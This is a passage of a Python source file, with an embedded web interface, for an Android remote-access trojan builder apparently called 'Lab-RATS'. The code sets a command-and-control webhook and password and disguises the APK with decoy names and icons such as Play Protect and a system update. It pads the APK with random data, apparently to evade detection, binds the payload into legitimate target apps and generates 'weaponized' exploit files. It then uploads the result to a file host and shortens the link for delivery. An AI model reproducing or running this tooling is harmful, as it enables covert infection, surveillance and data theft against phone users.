                minSdk: document.getElementById('cfg-min-sdk').value,
                decoyChoice: document.getElementById('cfg-decoy-choice').value,
                alias: document.getElementById('cfg-alias').value,
                keystorePass: document.getElementById('cfg-keystore-pass').value
            };

            fetch('/api/build-apk', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            })
            .then(r => r.json())
            .then(data => {
                if (buildProgressTimer) clearInterval(buildProgressTimer);
                bar.classList.remove('progress-animated');
                bar.style.width = '100%';
                btn.disabled = false;
                btn.innerHTML = 'BUILD APK';
                btn.style.opacity = '1';
                if (data.success) {
                    term.innerHTML += '> BUILD SUCCESSFUL!\n> Output Signed APK: ' + data.apkName + '\n';
                    document.getElementById('dl-btn').href = data.downloadUrl;
                    document.getElementById('dl-btn').innerText = '⬇️ DOWNLOAD SIGNED APK';
                } else {
                    term.innerHTML += '> BUILD_FAILED:\n' + (data.error || 'Unknown error') + '\n';
                }
            })
            .catch(err => {
                if (buildProgressTimer) clearInterval(buildProgressTimer);
                bar.classList.remove('progress-animated');
                bar.style.width = '0%';
                btn.disabled = false;
                btn.innerHTML = 'BUILD APK';
                btn.style.opacity = '1';
                term.innerHTML += '> BUILD_ERROR: Request failed: ' + err + '\n';
            });

            pollLogs();
        }

        function pollLogs() {
          const interval = setInterval(() => {
            fetch('/api/build-logs')
            .then(r => r.text())
            .then(logs => {
              if (logs) {
                const term = document.getElementById('term');
                term.innerText = logs;
                term.scrollTop = term.scrollHeight;
              }
            })
            .catch(() => {});
          }, 1500);

          setTimeout(() => clearInterval(interval), 180000);
        }

        function triggerBinder() {
            const targetApk = document.getElementById('cfg-target-apk').value;
            const webhook = document.getElementById('cfg-webhook').value;
            const term = document.getElementById('term');

            if (!targetApk) { alert('Please enter target APK file name.'); return; }

            term.innerHTML = '> RUNNING_PAYLOAD_BINDER (binder.py)...\\n';
            showTab('build', document.querySelectorAll('.tab-btn')[7]);

            fetch('/api/bind-apk', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ targetApk: targetApk, webhook: webhook })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    term.innerHTML += '> BINDING SUCCESSFUL!\\n> Bound Output APK: ' + data.apkName + '\\n';
                    document.getElementById('dl-btn').href = data.downloadUrl;
                } else {
                    term.innerHTML += '> BINDING_FAILED: ' + (data.error || 'Check binder.py dependencies.') + '\\n';
                }
            });
            pollLogs();
        }

        function triggerExploitGen() {
            const vector = document.getElementById('cfg-exploit-type').value;
            const param = document.getElementById('cfg-exploit-param').value;
            const webhook = document.getElementById('cfg-webhook').value;
            const term = document.getElementById('term');

            term.innerHTML = '> GENERATING_WEAPONIZED_EXPLOIT_VECTOR (' + vector + ')...\\n';
            showTab('build', document.querySelectorAll('.tab-btn')[7]);

            fetch('/api/generate-exploit', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ vector: vector, param: param, webhook: webhook })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    term.innerHTML += '> EXPLOIT GENERATION SUCCESSFUL!\\n> Output Vector File: ' + data.vectorFile + '\\n';
                } else {
                    term.innerHTML += '> EXPLOIT_GENERATION_FAILED: ' + (data.error || 'Check Java compiler.') + '\\n';
                }
            });
            pollLogs();
        }

        function uploadCloud() {
            const box = document.getElementById('cloud-url-box');
            box.innerText = 'UPLOADING TO LITTERBOX & GENERATING SHORT LINK...';
            fetch('/api/upload-cloud', { method: 'POST' })
            .then(r => r.json())
            .then(data => {
                if (data.success && data.shortUrl) {
                    box.innerHTML = 'DELIVERY URL: <a href="' + data.shortUrl + '" target="_blank" style="color:var(--neon-green); font-weight:bold;">' + data.shortUrl + '</a>';
                } else {
                    box.innerText = 'Cloud Upload Failed: ' + (data.error || 'Network timeout');
                }
            })
            .catch(() => { box.innerText = 'Upload Error'; });
        }
    </script>
</body>
</html>
"""

class BuilderHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path.startswith("/builder"):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(HTML_PAGE.encode('utf-8'))

        elif self.path == "/header_dashboard.png":
            img_path = os.path.join(PROJECT_DIR, "c2-server", "c2", "header_dashboard.png")
            if not os.path.exists(img_path):
                img_path = os.path.join(PROJECT_DIR, "app", "src", "main", "assets", "c2", "header_dashboard.png")
            if not os.path.exists(img_path):
                img_path = os.path.join(PROJECT_DIR, "desktop-agent", "assets", "header_dashboard.png")
            if os.path.exists(img_path):
                self.send_response(200)
                self.send_header("Content-Type", "image/png")
                self.send_header("Content-Length", str(os.path.getsize(img_path)))
                self.end_headers()
                with open(img_path, "rb") as f:
                    self.wfile.write(f.read())
            else:
                self.send_error(404, "Header Image Not Found")

        elif self.path.startswith("/icons/"):
            icon_name = os.path.basename(self.path)
            if icon_name == "system_update.png":
                svg_data = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="64" height="64"><rect width="24" height="24" rx="5" fill="#2d3748"/><path fill="#00f2ff" d="M19.43 12.98c.04-.32.07-.64.07-.98s-.03-.66-.07-.98l2.11-1.65c.19-.15.24-.42.12-.64l-2-3.46c-.12-.22-.39-.3-.61-.22l-2.49.85c-.52-.4-1.08-.73-1.69-.98l-.38-2.65C14.46 2.18 14.25 2 14 2h-4c-.25 0-.46.18-.49.42l-.38 2.65c-.61.25-1.17.59-1.69.98l-2.49-.85c-.22-.08-.49 0-.61.22l-2 3.46c-.13.22-.07.49.12.64l2.11 1.65c-.04.32-.07.65-.07.98s.03.66.07.98l-2.11 1.65c-.19.15-.24.42-.12.64l2 3.46c.12.22.39.3.61.22l2.49-.85c0.52.4 1.08.73 1.69.98l.38 2.65C9.54 21.82 9.75 22 10 22h4c0.25 0 .46-.18.49-.42l.38-2.65c0.61-.25 1.17-.59 1.69-.98l2.49.85c.22.08.49 0 .61-.22l2-3.46c.12-.22.07-.49-.12-.64l-2.11-1.65zM12 15.5c-1.93 0-3.5-1.57-3.5-3.5s1.57-3.5 3.5-3.5 3.5 1.57 3.5 3.5-1.57 3.5-3.5 3.5z"/></svg>"""
                self.send_response(200)
                self.send_header("Content-Type", "image/svg+xml")
                self.send_header("Content-Length", str(len(svg_data)))
                self.end_headers()
                self.wfile.write(svg_data.encode('utf-8'))
                return

            icon_map = {
                "playprotect.png": [
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/playprotect.png")
                ],
                "calculator.png": [
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/calculator_decoy.png")
                ],
                "weather.png": [
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/ic_weather.png")
                ],
                "smart_tutor.png": [
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/smarttutor_icon.png")
                ],
                "labrats_logo.png": [
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/app_logo.png")
                ],
                "android_system.png": [
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/default_app_icon_robot.png"),
                    os.path.join(PROJECT_DIR, "app/src/main/res/drawable/ic_android_system.png")
                ],
            }
            candidates = icon_map.get(icon_name, [])
            file_path = None
            for p in candidates:
                if os.path.exists(p):
                    file_path = p
                    break

            if file_path and os.path.exists(file_path):
                self.send_response(200)
                self.send_header("Content-Type", "image/png")
                self.send_header("Content-Length", str(os.path.getsize(file_path)))
                self.end_headers()
                with open(file_path, "rb") as f:
                    self.wfile.write(f.read())
            else:
                self.send_error(404, "Icon Not Found")

        elif self.path == "/api/config":
            cfg = self.read_current_config()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(cfg).encode('utf-8'))

        elif self.path == "/api/check-reqs":
            reqs = self.run_requirements_check()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(reqs).encode('utf-8'))

        elif self.path == "/api/build-logs":
            logs = ""
            if os.path.exists(LOG_FILE):
                try:
                    with open(LOG_FILE, "r", encoding="utf-8", errors="ignore") as f:
                        lines = f.readlines()
                        logs = "".join(lines[-40:])
                except Exception:
                    pass
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.end_headers()
            self.wfile.write(logs.encode('utf-8'))

        elif self.path.startswith("/output/"):
            file_name = os.path.basename(self.path)
            file_path = os.path.join(OUTPUT_DIR, file_name)
            if not os.path.exists(file_path):
                file_path = os.path.join(PROJECT_DIR, "app", "build", "outputs", "apk", "release", "app-release-unsigned.apk")
            if os.path.exists(file_path):
                self.send_response(200)
                self.send_header("Content-Type", "application/vnd.android.package-archive")
                self.send_header("Content-Disposition", f'attachment; filename="{file_name}"')
                self.send_header("Content-Length", str(os.path.getsize(file_path)))
                self.end_headers()
                with open(file_path, "rb") as f:
                    self.wfile.write(f.read())
            else:
                self.send_error(404, "File Not Found")
        else:
            super().do_GET()

    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(content_length) if content_length > 0 else b'{}'
        data = {}
        try:
            data = json.loads(body.decode('utf-8'))
        except Exception:
            pass

        if self.path == "/api/build-apk":
            res = self.process_full_build(data)
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(res).encode('utf-8'))

        elif self.path == "/api/bind-apk":
            res = self.process_bind_apk(data)
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(res).encode('utf-8'))

        elif self.path == "/api/generate-exploit":
            res = self.process_generate_exploit(data)
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(res).encode('utf-8'))

        elif self.path == "/api/upload-cloud":
            res = self.process_cloud_upload()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(res).encode('utf-8'))
        else:
            self.send_error(404, "Unknown Endpoint")

    def run_requirements_check(self):
        reqs = []

        # 1. Java JDK Check
        java_pass = False
        java_details = "Not Found (JDK 17/21 required)"
        try:
            p = subprocess.run(["java", "-version"], capture_output=True, text=True)
            out = p.stderr or p.stdout
            if out and "version" in out.lower():
                java_pass = True
                java_details = out.splitlines()[0]
        except Exception:
            pass
        reqs.append({"name": "Java JDK Runtime", "pass": java_pass, "details": java_details})

        # 2. Java Compiler (javac) Check
        javac_pass = False
        javac_details = "Not Found (Required for Exploit Lab)"
        try:
            p = subprocess.run(["javac", "-version"], capture_output=True, text=True)
            out = p.stdout or p.stderr
            if out:
                javac_pass = True
                javac_details = out.strip()
        except Exception:
            pass
        reqs.append({"name": "Java Compiler (javac)", "pass": javac_pass, "details": javac_details})

        # 3. Keytool Signing Utility
        kt_pass = False
        kt_details = "Not Found"
        try:
            p = subprocess.run(["keytool", "-help"], capture_output=True, text=True)
            if p.returncode == 0:
                kt_pass = True
                kt_details = "Installed & Ready"
        except Exception:
            pass
        reqs.append({"name": "Android Keytool Utility", "pass": kt_pass, "details": kt_details})

        # 4. Gradle Wrapper Check
        gradle_pass = False
        gradle_details = "gradlew file missing"
        gw_path = os.path.join(PROJECT_DIR, "gradlew.bat" if sys.platform == "win32" else "gradlew")
        if os.path.exists(gw_path):
            gradle_pass = True
            gradle_details = f"Wrapper Found ({os.path.basename(gw_path)})"
        reqs.append({"name": "Gradle Wrapper (gradlew)", "pass": gradle_pass, "details": gradle_details})

        # 5. Android SDK Path
        sdk_pass = False
        sdk_details = "sdk.dir missing in local.properties"
        local_props = os.path.join(PROJECT_DIR, "local.properties")
        if os.path.exists(local_props):
            with open(local_props, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    if line.startswith("sdk.dir="):
                        sdk_pass = True
                        sdk_details = line.strip()
                        break
        reqs.append({"name": "Android SDK Configuration", "pass": sdk_pass, "details": sdk_details})

        # 6. cURL Network Utility
        curl_pass = False
        curl_details = "Not Found (Required for Litterbox Upload)"
        try:
            p = subprocess.run("curl --version", shell=True, capture_output=True, text=True)
            if p.returncode == 0:
                curl_pass = True
                curl_details = p.stdout.splitlines()[0] if p.stdout else "cURL Ready"
        except Exception:
            pass
        reqs.append({"name": "cURL Network Utility", "pass": curl_pass, "details": curl_details})

        return reqs

    def read_current_config(self):
        cfg = {
            "webhook": "",
            "passcode": "admin1337",
            "encryptionKey": "TacticalKey2026SecureGCM",
            "appName": "Sympatico Utility",
            "pkgName": "com.android.sympatico.utility",
            "verName": "2.1.7",
            "minSdk": "21",
            "decoyChoice": "1"
        }
        local_props = os.path.join(PROJECT_DIR, "local.properties")
        if os.path.exists(local_props):
            with open(local_props, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    if "=" in line:
                        k, v = line.strip().split("=", 1)
                        if k == "WEBHOOK_URL": cfg["webhook"] = v
                        elif k == "C2_PASSWORD": cfg["passcode"] = v
                        elif k == "DECOY_CHOICE": cfg["decoyChoice"] = v
                        elif k == "ENCRYPTION_KEY": cfg["encryptionKey"] = v

        bg_file = os.path.join(PROJECT_DIR, "app", "build.gradle")
        if os.path.exists(bg_file):
            with open(bg_file, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
                m_app = re.search(r'applicationId\s+["\']([^"\']+)["\']', content)
                if m_app: cfg["pkgName"] = m_app.group(1)
                m_ver = re.search(r'versionName\s+["\']([^"\']+)["\']', content)
                if m_ver: cfg["verName"] = m_ver.group(1)
                m_sdk = re.search(r'minSdk\s+([0-9]+)', content)
                if m_sdk: cfg["minSdk"] = m_sdk.group(1)

        str_xml = os.path.join(PROJECT_DIR, "app", "src", "main", "res", "values", "strings.xml")
        if os.path.exists(str_xml):
            with open(str_xml, "r", encoding="utf-8", errors="ignore") as f:
                m_name = re.search(r'<string name="app_name">([^<]+)</string>', f.read())
                if m_name: cfg["appName"] = m_name.group(1)

        return cfg

    def process_full_build(self, data):
        try:
            webhook = data.get("webhook", "")
            passcode = data.get("passcode", "admin1337")
            enc_key = data.get("encryptionKey", "").strip()
            if not enc_key:
                enc_key = "".join(random.choices(string.ascii_letters + string.digits, k=16))
            app_name = data.get("appName", "Sympatico Utility")
            pkg_name = data.get("pkgName", "com.android.sympatico.utility")
            ver_name = data.get("verName", "2.1.7")
            min_sdk = data.get("minSdk", "21")
            decoy_choice = data.get("decoyChoice", "1")
            alias = data.get("alias", "sympatico-utility")
            keystore_pass = data.get("keystorePass", "123456")

            # 1. Update local.properties
            local_props = os.path.join(PROJECT_DIR, "local.properties")
            props_lines = []
            if os.path.exists(local_props):
                with open(local_props, "r", encoding="utf-8", errors="ignore") as f:
                    for l in f:
                        if not any(l.startswith(prefix) for prefix in ["WEBHOOK_URL=", "C2_PASSWORD=", "DECOY_CHOICE=", "ENCRYPTION_KEY=", "APP_ID="]):
                            props_lines.append(l.strip())

            props_lines.append(f"WEBHOOK_URL={webhook}")
            props_lines.append(f"C2_PASSWORD={passcode}")
            props_lines.append(f"DECOY_CHOICE={decoy_choice}")
            props_lines.append(f"ENCRYPTION_KEY={enc_key}")
            props_lines.append(f"APP_ID={pkg_name}")

            with open(local_props, "w", encoding="utf-8") as f:
                f.write("\n".join(props_lines) + "\n")

            # 2. Update app/build.gradle
            bg_file = os.path.join(PROJECT_DIR, "app", "build.gradle")
            if os.path.exists(bg_file):
                with open(bg_file, "r", encoding="utf-8", errors="ignore") as f:
                    bg_content = f.read()
                bg_content = re.sub(r'applicationId\s+["\'][^"\']+["\']', f'applicationId "{pkg_name}"', bg_content)
                bg_content = re.sub(r'versionName\s+["\'][^"\']+["\']', f'versionName "{ver_name}"', bg_content)
                bg_content = re.sub(r'minSdk\s+[0-9]+', f'minSdk {min_sdk}', bg_content)
                with open(bg_file, "w", encoding="utf-8") as f:
                    f.write(bg_content)

            # 3. Update strings.xml
            str_xml = os.path.join(PROJECT_DIR, "app", "src", "main", "res", "values", "strings.xml")
            if os.path.exists(str_xml):
                with open(str_xml, "r", encoding="utf-8", errors="ignore") as f:
                    str_content = f.read()
                str_content = re.sub(r'<string name="app_name">[^<]+</string>', f'<string name="app_name">{app_name}</string>', str_content)
                with open(str_xml, "w", encoding="utf-8") as f:
                    f.write(str_content)

            # 4. Keystore Generation if missing
            ks_path = os.path.join(PROJECT_DIR, "sympatico-utility.jks")
            if not os.path.exists(ks_path):
                ks_cmd = ["keytool", "-genkeypair", "-alias", alias, "-keyalg", "RSA", "-keysize", "2048", "-validity", "9125", "-keystore", ks_path, "-storepass", keystore_pass, "-keypass", keystore_pass, "-dname", "CN=LabRATS, O=LabRATS, C=US"]
                subprocess.run(ks_cmd, capture_output=True)

                ks_props = os.path.join(PROJECT_DIR, "keystore.properties")
                with open(ks_props, "w", encoding="utf-8") as f:
                    f.write(f"storeFile=sympatico-utility.jks\nstorePassword={keystore_pass}\nkeyAlias={alias}\nkeyPassword={keystore_pass}\n")

            # 5. Asset Metadata Entropy Randomization
            sys_asset_dir = os.path.join(PROJECT_DIR, "app", "src", "main", "assets", "sys")
            os.makedirs(sys_asset_dir, exist_ok=True)
            for i in range(1, 4):
                rand_bytes = os.urandom(512)
                with open(os.path.join(sys_asset_dir, f"metadata_{i}.dat"), "wb") as f:
                    f.write(rand_bytes)

            # 6. Execute Gradle Build
            if sys.platform == "win32":
                gradle_cmd = f'cd /d "{PROJECT_DIR}" && gradlew.bat assembleRelease --parallel'
            else:
                gradle_cmd = f'cd "{PROJECT_DIR}" && chmod +x gradlew && ./gradlew assembleRelease --parallel'

            with open(LOG_FILE, "w", encoding="utf-8") as f_log:
                proc = subprocess.Popen(gradle_cmd, shell=True, stdout=f_log, stderr=subprocess.STDOUT)
                proc.wait()

            build_apk = os.path.join(PROJECT_DIR, "app", "build", "outputs", "apk", "release", "app-release.apk")
            if not os.path.exists(build_apk):
                build_apk = os.path.join(PROJECT_DIR, "app", "build", "outputs", "apk", "debug", "app-debug.apk")

            if os.path.exists(build_apk):
                safe_name = re.sub(r'[^\w\-\.]', '_', app_name.strip())
                if not safe_name or safe_name == "_":
                    safe_name = "LabRATS_Payload"
                out_apk_name = f"{safe_name}.apk"
                out_apk = os.path.join(OUTPUT_DIR, out_apk_name)

                with open(build_apk, "rb") as f_in, open(out_apk, "wb") as f_out:
                    f_out.write(f_in.read())

                return {
                    "success": True,
                    "apkName": out_apk_name,
                    "downloadUrl": f"/output/{out_apk_name}"
                }
            else:
                return {"success": False, "error": "APK compilation failed. Check build logs."}

        except Exception as e:
            return {"success": False, "error": str(e)}

    def process_bind_apk(self, data):
        target_apk = data.get("targetApk", "")
        webhook = data.get("webhook", "")
        if not target_apk:
            return {"success": False, "error": "Target APK required"}

        binder_script = os.path.join(SCRIPT_DIR, "binder.py")
        cmd = f'python3 "{binder_script}" -t "{target_apk}"'
        if webhook:
            cmd += f' -u "{webhook}"'

        with open(LOG_FILE, "w", encoding="utf-8") as f_log:
            proc = subprocess.Popen(cmd, shell=True, stdout=f_log, stderr=subprocess.STDOUT)
            proc.wait()

        bound_output = os.path.join(SCRIPT_DIR, "bind_output")
        if os.path.exists(bound_output):
            files = [f for f in os.listdir(bound_output) if f.endswith(".apk")]
            if files:
                latest_apk = sorted(files, key=lambda x: os.path.getmtime(os.path.join(bound_output, x)))[-1]
                src = os.path.join(bound_output, latest_apk)
                dst = os.path.join(OUTPUT_DIR, latest_apk)
                with open(src, "rb") as f_in, open(dst, "wb") as f_out:
                    f_out.write(f_in.read())

                return {
                    "success": True,
                    "apkName": latest_apk,
                    "downloadUrl": f"/output/{latest_apk}"
                }

        return {"success": False, "error": "Payload binding failed. See terminal build logs."}

    def process_generate_exploit(self, data):
        vector = data.get("vector", "mp4")
        param = data.get("param", "")
        webhook = data.get("webhook", "https://your-c2-server.onrender.com")

        exploit_src = os.path.join(PROJECT_DIR, "app", "src", "main", "java", "com", "labs", "labrats", "exploits", "ExploitLab.java")
        temp_bin = os.path.join(SCRIPT_DIR, "bin")
        os.makedirs(temp_bin, exist_ok=True)

        compile_cmd = f'javac -sourcepath "{os.path.join(PROJECT_DIR, "app", "src", "main", "java")}" -d "{temp_bin}" "{exploit_src}"'
        proc1 = subprocess.run(compile_cmd, shell=True, capture_output=True, text=True)
        if proc1.returncode != 0:
            return {"success": False, "error": "ExploitLab compilation error: " + proc1.stderr}

        exec_cmd = f'cd "{OUTPUT_DIR}" && java -cp "{temp_bin}" com.labs.labrats.exploits.ExploitLab "{vector}" "{webhook}" "{param}"'
        proc2 = subprocess.run(exec_cmd, shell=True, capture_output=True, text=True)

        if os.path.exists(OUTPUT_DIR):
            files = [f for f in os.listdir(OUTPUT_DIR) if f != "app-release-signed.apk"]
            if files:
                latest_file = sorted(files, key=lambda x: os.path.getmtime(os.path.join(OUTPUT_DIR, x)))[-1]
                return {
                    "success": True,
                    "vectorFile": latest_file,
                    "downloadUrl": f"/output/{latest_file}"
                }

        return {"success": True, "vectorFile": f"payload_{vector}.out", "output": proc2.stdout}

    def process_cloud_upload(self):
        target_apk = os.path.join(OUTPUT_DIR, "app-release-signed.apk")
        if not os.path.exists(target_apk):
            files = [f for f in os.listdir(OUTPUT_DIR) if f.endswith(".apk")]
            if files:
                target_apk = os.path.join(OUTPUT_DIR, files[-1])

        if not os.path.exists(target_apk):
            return {"success": False, "error": "No compiled APK found in output folder."}

        try:
            curl_cmd = f'curl -sS --connect-timeout 5 --max-time 20 -F "reqtype=fileupload" -F "time=72h" -F "fileToUpload=@{target_apk}" https://litterbox.catbox.moe/resources/internals/api.php'
            proc = subprocess.run(curl_cmd, shell=True, capture_output=True, text=True)
            raw_url = proc.stdout.strip()
            if raw_url.startswith("http"):
                short_cmd = f'curl -s --connect-timeout 5 "https://is.gd/create.php?format=simple&url={raw_url}"'
                proc2 = subprocess.run(short_cmd, shell=True, capture_output=True, text=True)
                short_url = proc2.stdout.strip()
                if short_url.startswith("http"):
                    return {"success": True, "shortUrl": short_url, "rawUrl": raw_url}
                return {"success": True, "shortUrl": raw_url, "rawUrl": raw_url}
            return {"success": False, "error": "Litterbox upload failed: " + proc.stderr}
        except Exception as e:
            return {"success": False, "error": str(e)}

def launch_browser():
    url = f"http://localhost:{PORT}"
    try:
        if sys.platform == "darwin":
            subprocess.run(["open", url], check=False)
        elif sys.platform == "win32":
            os.startfile(url)
        else:
            subprocess.run(["xdg-open", url], check=False)
    except Exception:
        webbrowser.open(url)

if __name__ == "__main__":
    print(f"[*] Starting Lab-RATS Tactical GUI Builder on http://localhost:{PORT}")
    threading.Thread(target=launch_browser, daemon=True).start()
    server = socketserver.TCPServer(("", PORT), BuilderHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Builder server stopped.")
        sys.exit(0)
